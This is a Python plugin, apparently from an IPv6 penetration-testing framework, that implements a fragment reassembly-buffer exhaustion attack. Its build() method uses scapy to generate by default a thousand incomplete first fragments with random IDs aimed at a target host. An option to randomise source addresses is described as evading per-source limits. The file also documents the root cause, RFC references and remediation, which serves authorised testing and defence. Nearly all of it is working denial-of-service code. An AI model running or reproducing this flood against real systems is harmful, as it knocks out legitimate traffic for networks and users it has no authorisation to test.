"""Fragment reassembly-buffer exhaustion (survey 2.7).

Root cause: when a host receives the first fragment of a datagram it allocates
reassembly state and holds it until the rest arrive or a timer (typically 60 s) expires.
An attacker who sends only *first* fragments - each a distinct datagram (unique
Identification), M=1, never completed - forces the victim to hold many reassembly
buffers at once, exhausting memory or the fragment table and dropping legitimate
fragmented traffic. The IPv6 analogue of the classic IPv4 "rose"/fragment flood.
"""
from __future__ import annotations

import random

from scapy.layers.inet6 import IPv6, IPv6ExtHdrFragment
from scapy.packet import Raw

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class FragmentFlood(AttackPlugin):
    id = "frag-flood"
    name = "Fragment reassembly-buffer exhaustion"
    category = "frag"
    aliases = ("frag-dos",)
    description = (
        "Flood a target with incomplete first fragments (unique IDs, M=1, never completed) "
        "to exhaust its reassembly buffers and drop legitimate fragmented traffic."
    )
    survey_ref = "2.7"
    rfc_refs = ("RFC 8200 Sec 4.5", "RFC 5722")
    efficacy = (
        "Only where the target reassembles with bounded buffers and no per-source limit; "
        "reassembly caps and drop-incomplete timers mitigate, and it needs a sustained send."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("num", "number of distinct incomplete datagrams to open",
                         default=1000, type=int),
            PluginOption("size", "payload bytes per first fragment (multiple of 8)",
                         default=1280, type=int),
            PluginOption("src-prefix", "randomise IPv6 source within this prefix "
                         "(evades per-source caps)", default=None),
            PluginOption("dst-mac", "explicit dst MAC (skips ND resolution)", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        src_ip = ctx.src_ip
        src_prefix = ctx.opt("src-prefix")
        dst = ctx.target_host("2001:db8::1")
        num = max(1, int(ctx.opt("num", 1000)))
        size = max(8, int(ctx.opt("size", 1280)) // 8 * 8)

        dst_mac = wire.peer_mac(dst, ctx.interface,
                                sending=ctx.mode.sends_packets, explicit=ctx.opt("dst-mac"))
        payload = Raw(b"\x00" * size)
        pkts = []
        for _ in range(num):
            fid = random.getrandbits(32)
            sip = wire.random_host(src_prefix) if src_prefix else src_ip
            pkts.append(wire.ether_for(dst, src_mac, dst_mac)
                        / IPv6(src=sip, dst=dst)
                        / IPv6ExtHdrFragment(id=fid, offset=0, m=1, nh=59) / payload)
        return pkts

    def remediation(self) -> str:
        return (
            "Cap per-source reassembly state and lower the reassembly timeout; rate-limit "
            "fragments and drop datagrams whose first fragment is suspiciously small (RFC 7112)."
        )
